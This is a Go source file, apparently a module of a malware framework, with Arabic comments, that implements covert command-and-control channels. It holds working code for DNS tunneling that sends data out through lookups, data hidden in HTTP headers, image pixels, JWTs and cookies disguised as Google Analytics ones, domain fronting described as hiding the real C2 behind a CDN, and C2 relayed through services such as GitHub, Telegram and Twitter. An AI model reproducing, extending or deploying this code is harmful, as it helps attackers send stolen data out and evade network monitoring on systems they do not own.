package core

import (
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"crypto/hmac"
	"crypto/rand"
	"crypto/sha256"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"time"
)

// ─── Steganographic Communication Engine ───────────────────────
// إخفاء الاتصالات داخل ترافيك الشبكة العادي

type StegoEngine struct {
	mu        sync.RWMutex
	password  []byte
	salt      []byte
	userAgent string
	client    *http.Client
}

var GlobalStego *StegoEngine

func InitStegoEngine(password string) *StegoEngine {
	salt := make([]byte, 16)
	rand.Read(salt)
	se := &StegoEngine{
		password:  DeriveRuntimeKey(password),
		salt:      salt,
		userAgent: RandomUserAgent(),
		client: &http.Client{
			Timeout: 30 * time.Second,
			Transport: &http.Transport{
				IdleConnTimeout: 30 * time.Second,
				MaxIdleConns:    10,
			},
		},
	}
	GlobalStego = se
	return se
}

// 1. DNS Tunneling
// إخفاء البيانات في استعلامات DNS

type DNSTunnel struct {
	domain   string
	resolver string
}

func NewDNSTunnel(domain, resolver string) *DNSTunnel {
	return &DNSTunnel{
		domain:   domain,
		resolver: resolver,
	}
}

func (dt *DNSTunnel) Encode(data []byte) string {
	encoded := base64.RawURLEncoding.EncodeToString(data)
	parts := chunkString(encoded, 50)
	var queries []string
	for i, part := range parts {
		queries = append(queries, fmt.Sprintf("%d.%s.%s", i, part, dt.domain))
	}
	return strings.Join(queries, "\n")
}

func (dt *DNSTunnel) Decode(query string) ([]byte, error) {
	parts := strings.SplitN(query, ".", 3)
	if len(parts) < 3 {
		return nil, fmt.Errorf("invalid DNS query format")
	}
	data, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return nil, fmt.Errorf("base64 decode: %w", err)
	}
	return data, nil
}

func (dt *DNSTunnel) Send(data []byte) ([]byte, error) {
	encoded := dt.Encode(data)
	lines := strings.Split(encoded, "\n")
	var responses []string
	for _, line := range lines {
		if line == "" {
			continue
		}
		addrs, err := net.LookupHost(line)
		if err != nil {
			responses = append(responses, err.Error())
			continue
		}
		responses = append(responses, addrs...)
	}
	return []byte(strings.Join(responses, ",")), nil
}

// 2. HTTP Header Steganography
// إخفاء البيانات في headers الـ HTTP العادية

type HTTPHeaderStego struct {
	headers []string
}

func NewHTTPHeaderStego() *HTTPHeaderStego {
	return &HTTPHeaderStego{
		headers: []string{
			"X-Request-Id", "X-Cache", "X-Content-Type-Options",
			"X-Frame-Options", "X-XSS-Protection",
			"Referrer-Policy", "Age", "Via",
			"X-Amz-Cf-Id", "X-Amzn-Trace-Id",
			"CF-Ray", "CF-Cache-Status",
		},
	}
}

func (hs *HTTPHeaderStego) EncodeInHeaders(data []byte, headers map[string]string) map[string]string {
	if headers == nil {
		headers = make(map[string]string)
	}

	encoded := base64.RawURLEncoding.EncodeToString(data)
	chunks := chunkString(encoded, 20)

	for i, chunk := range chunks {
		if i >= len(hs.headers) {
			break
		}
		headers[hs.headers[i]] = chunk
	}

	return headers
}

func (hs *HTTPHeaderStego) DecodeFromHeaders(headers http.Header) ([]byte, error) {
	var parts []string
	for _, h := range hs.headers {
		if v := headers.Get(h); v != "" {
			parts = append(parts, v)
		}
	}
	if len(parts) == 0 {
		return nil, fmt.Errorf("no stego headers found")
	}
	combined := strings.Join(parts, "")
	return base64.RawURLEncoding.DecodeString(combined)
}

// 3. Image Steganography (LSB)
// إخفاء البيانات في وحدات البكسل الأقل أهمية

type LSBStego struct{}

func (ls *LSBStego) Encode(payload []byte, carrier []byte) []byte {
	payloadLen := len(payload)
	header := make([]byte, 4)
	binary.BigEndian.PutUint32(header, uint32(payloadLen))

	fullData := append(header, payload...)
	fullDataLen := len(fullData) * 8

	if fullDataLen > len(carrier) {
		carrier = append(carrier, make([]byte, fullDataLen-len(carrier))...)
	}

	for i := 0; i < fullDataLen && i < len(carrier); i++ {
		byteIdx := i / 8
		bitIdx := uint(i % 8)
		if byteIdx < len(fullData) {
			bit := (fullData[byteIdx] >> bitIdx) & 1
			carrier[i] = (carrier[i] & 0xFE) | byte(bit)
		}
	}

	return carrier
}

func (ls *LSBStego) Decode(carrier []byte) ([]byte, error) {
	if len(carrier) < 32 {
		return nil, fmt.Errorf("carrier too short")
	}

	var headerBytes [4]byte
	for i := 0; i < 32; i++ {
		byteIdx := i / 8
		bitIdx := uint(i % 8)
		bit := carrier[i] & 1
		headerBytes[byteIdx] |= bit << bitIdx
	}

	payloadLen := int(binary.BigEndian.Uint32(headerBytes[:]))
	if payloadLen <= 0 || payloadLen > len(carrier)/8 {
		return nil, fmt.Errorf("invalid payload length: %d", payloadLen)
	}

	payload := make([]byte, payloadLen)
	totalBits := payloadLen * 8

	for i := 0; i < totalBits && (i+32) < len(carrier); i++ {
		byteIdx := i / 8
		bitIdx := uint(i % 8)
		carrierIdx := i + 32
		if carrierIdx < len(carrier) {
			bit := carrier[carrierIdx] & 1
			payload[byteIdx] |= bit << bitIdx
		}
	}

	return payload, nil
}

// 4. Timing-based Communication
// إخفاء البيانات في توقيت الحزم

type TimingChannel struct {
	baseDelay  time.Duration
	bitDelay   time.Duration
}

func NewTimingChannel(baseMs, bitMs int) *TimingChannel {
	return &TimingChannel{
		baseDelay: time.Duration(baseMs) * time.Millisecond,
		bitDelay:  time.Duration(bitMs) * time.Millisecond,
	}
}

func (tc *TimingChannel) EncodeBit(bit byte) {
	if bit == 1 {
		time.Sleep(tc.baseDelay + tc.bitDelay)
	} else {
		time.Sleep(tc.baseDelay)
	}
}

func (tc *TimingChannel) EncodeByte(b byte) {
	for i := 0; i < 8; i++ {
		bit := (b >> i) & 1
		tc.EncodeBit(bit)
	}
}

func (tc *TimingChannel) SendByte(w io.Writer, b byte) error {
	tc.EncodeByte(b)
	_, err := w.Write([]byte{0})
	return err
}

// 5. Cookie-based Steganography
// إخفاء البيانات في ملفات تعريف الارتباط

type CookieStego struct{}

func (cs *CookieStego) EncodeInCookies(data []byte) []*http.Cookie {
	encoded := base64.RawURLEncoding.EncodeToString(data)
	chunks := chunkString(encoded, 40)
	var cookies []*http.Cookie
	for i, chunk := range chunks {
		name := fmt.Sprintf("_ga_%X", i)
		cookies = append(cookies, &http.Cookie{
			Name:    name,
			Value:   chunk,
			Path:    "/",
			MaxAge:  3600,
			Secure:  true,
			HttpOnly: true,
		})
	}
	return cookies
}

func (cs *CookieStego) DecodeFromCookies(cookies []*http.Cookie) ([]byte, error) {
	parts := make([]string, len(cookies))
	for _, c := range cookies {
		var idx int
		if n, err := fmt.Sscanf(c.Name, "_ga_%X", &idx); err == nil && n == 1 {
			if idx < len(parts) {
				parts[idx] = c.Value
			}
		}
	}
	var combined string
	for _, p := range parts {
		combined += p
	}
	if combined == "" {
		return nil, fmt.Errorf("no cookie data found")
	}
	return base64.RawURLEncoding.DecodeString(combined)
}

// 6. JWT Token Steganography
// إخفاء البيانات داخل توكنات JWT

type JWTStego struct{}

func (js *JWTStego) EncodeInJWT(data []byte) string {
	header := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"HS256","typ":"JWT"}`))
	encodedPayload := base64.RawURLEncoding.EncodeToString(data)
	return fmt.Sprintf("%s.%s.%s", header, encodedPayload, "fake_signature")
}

func (js *JWTStego) DecodeFromJWT(jwt string) ([]byte, error) {
	parts := strings.Split(jwt, ".")
	if len(parts) != 3 {
		return nil, fmt.Errorf("invalid JWT format")
	}
	return base64.RawURLEncoding.DecodeString(parts[1])
}

// 7. HTTP/2 Frame Padding
// إخفاء البيانات في padding إطارات HTTP/2

type HTTP2Padding struct{}

func (h2 *HTTP2Padding) AddPadding(data []byte, minPad int) []byte {
	padLen := minPad
	extra := make([]byte, 1)
	rand.Read(extra)
	padLen += int(extra[0]) % 32

	padding := make([]byte, padLen)
	rand.Read(padding)

	frame := make([]byte, 1+len(data)+padLen)
	frame[0] = byte(padLen)
	copy(frame[1:], data)
	copy(frame[1+len(data):], padding)

	return frame
}

func (h2 *HTTP2Padding) RemovePadding(frame []byte) ([]byte, error) {
	if len(frame) < 1 {
		return nil, fmt.Errorf("frame too short")
	}
	padLen := int(frame[0])
	if padLen >= len(frame) {
		return nil, fmt.Errorf("invalid padding length")
	}
	dataLen := len(frame) - 1 - padLen
	if dataLen < 0 {
		return nil, fmt.Errorf("negative data length")
	}
	return frame[1 : 1+dataLen], nil
}

// ─── Domain Fronting ───────────────────────────────────────────
// استخدام CDN لإخفاء الـ C2 الحقيقي

type DomainFront struct {
	frontDomain string
	realHost    string
	path        string
	client      *http.Client
}

func NewDomainFront(frontDomain, realHost, path string) *DomainFront {
	return &DomainFront{
		frontDomain: frontDomain,
		realHost:    realHost,
		path:        path,
		client: &http.Client{
			Timeout: 30 * time.Second,
			Transport: &http.Transport{
				TLSClientConfig: &tls.Config{
					InsecureSkipVerify: false,
					ServerName:         frontDomain,
				},
			},
		},
	}
}

func (df *DomainFront) Send(data []byte) ([]byte, error) {
	req, err := http.NewRequest("POST", fmt.Sprintf("https://%s%s", df.frontDomain, df.path),
		bytes.NewReader(data))
	if err != nil {
		return nil, err
	}
	req.Host = df.realHost
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", RandomUserAgent())
	req.Header.Set("Accept", "*/*")

	resp, err := df.client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()

	return io.ReadAll(resp.Body)
}

// ─── Traffic Shaping / Jitter ──────────────────────────────────

type TrafficShaper struct {
	mu         sync.Mutex
	minDelay   time.Duration
	maxDelay   time.Duration
	burstSize  int
	burst      int
}

func NewTrafficShaper(minMs, maxMs int, burstSize int) *TrafficShaper {
	return &TrafficShaper{
		minDelay:  time.Duration(minMs) * time.Millisecond,
		maxDelay:  time.Duration(maxMs) * time.Millisecond,
		burstSize: burstSize,
	}
}

func (ts *TrafficShaper) Wait() {
	ts.mu.Lock()
	if ts.burst >= ts.burstSize {
		delay := ts.minDelay
		extra := make([]byte, 1)
		rand.Read(extra)
		delay += time.Duration(int(extra[0])) * (ts.maxDelay - ts.minDelay) / 255
		ts.mu.Unlock()
		time.Sleep(delay)
		ts.mu.Lock()
		ts.burst = 0
	} else {
		ts.burst++
	}
	ts.mu.Unlock()
}



// ─── Encrypted Connection Wrapper ──────────────────────────────

type EncryptedConn struct {
	conn    net.Conn
	key     []byte
	readBuf bytes.Buffer
}

func NewEncryptedConn(conn net.Conn, key []byte) *EncryptedConn {
	return &EncryptedConn{
		conn: conn,
		key:  key,
	}
}

func (ec *EncryptedConn) Write(data []byte) (int, error) {
	block, err := aes.NewCipher(ec.key)
	if err != nil {
		return 0, err
	}
	iv := make([]byte, aes.BlockSize)
	rand.Read(iv)
	padded := pkcs7Pad(data, aes.BlockSize)
	ciphertext := make([]byte, len(padded))
	mode := cipher.NewCBCEncrypter(block, iv)
	mode.CryptBlocks(ciphertext, padded)

	frame := append(iv, ciphertext...)
	frameLen := make([]byte, 4)
	binary.BigEndian.PutUint32(frameLen, uint32(len(frame)))

	packet := append(frameLen, frame...)
	return ec.conn.Write(packet)
}

func (ec *EncryptedConn) Read() ([]byte, error) {
	lenBuf := make([]byte, 4)
	if _, err := io.ReadFull(ec.conn, lenBuf); err != nil {
		return nil, err
	}
	frameLen := binary.BigEndian.Uint32(lenBuf)
	if frameLen > 1024*1024 {
		return nil, fmt.Errorf("frame too large: %d", frameLen)
	}

	frame := make([]byte, frameLen)
	if _, err := io.ReadFull(ec.conn, frame); err != nil {
		return nil, err
	}
	if len(frame) < aes.BlockSize {
		return nil, fmt.Errorf("frame too short")
	}
	iv := frame[:aes.BlockSize]
	ciphertext := frame[aes.BlockSize:]

	block, err := aes.NewCipher(ec.key)
	if err != nil {
		return nil, err
	}
	if len(ciphertext)%aes.BlockSize != 0 {
		return nil, fmt.Errorf("ciphertext not aligned")
	}
	plaintext := make([]byte, len(ciphertext))
	mode := cipher.NewCBCDecrypter(block, iv)
	mode.CryptBlocks(plaintext, ciphertext)

	return pkcs7Unpad(plaintext)
}

// ─── C2 via Legitimate Services (Steganography) ────────────────
// إخفاء الـ C2 داخل خدمات شرعية مثل GitHub, Telegram, Twitter

type ServiceC2 struct {
	writeURL  string
	readURL   string
	authToken string
	client    *http.Client
	encodeFn  func([]byte) []byte
	decodeFn  func([]byte) ([]byte, error)
}

func NewServiceC2(writeURL, readURL, authToken string) *ServiceC2 {
	return &ServiceC2{
		writeURL:  writeURL,
		readURL:   readURL,
		authToken: authToken,
		client:    &http.Client{Timeout: 30 * time.Second},
	}
}

func (sc *ServiceC2) Post(data []byte) error {
	if sc.encodeFn != nil {
		data = sc.encodeFn(data)
	}
	req, err := http.NewRequest("POST", sc.writeURL, bytes.NewReader(data))
	if err != nil {
		return err
	}
	req.Header.Set("Authorization", "Bearer "+sc.authToken)
	req.Header.Set("Content-Type", "application/octet-stream")
	req.Header.Set("User-Agent", RandomUserAgent())

	resp, err := sc.client.Do(req)
	if err != nil {
		return err
	}
	return resp.Body.Close()
}

func (sc *ServiceC2) Fetch() ([]byte, error) {
	req, err := http.NewRequest("GET", sc.readURL, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("Authorization", "Bearer "+sc.authToken)
	req.Header.Set("User-Agent", RandomUserAgent())

	resp, err := sc.client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()

	data, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, err
	}
	if sc.decodeFn != nil {
		return sc.decodeFn(data)
	}
	return data, nil
}

// ─── Utility ──────────────────────────────────────────────────

func chunkString(s string, chunkSize int) []string {
	if len(s) == 0 {
		return []string{""}
	}
	var chunks []string
	for i := 0; i < len(s); i += chunkSize {
		end := i + chunkSize
		if end > len(s) {
			end = len(s)
		}
		chunks = append(chunks, s[i:end])
	}
	return chunks
}

func HMACSHA256(key, data []byte) []byte {
	mac := hmac.New(sha256.New, key)
	mac.Write(data)
	return mac.Sum(nil)
}

var _ = hex.EncodeToString
var _ = json.Marshal
var _ = url.Parse
var _ = net.Dial
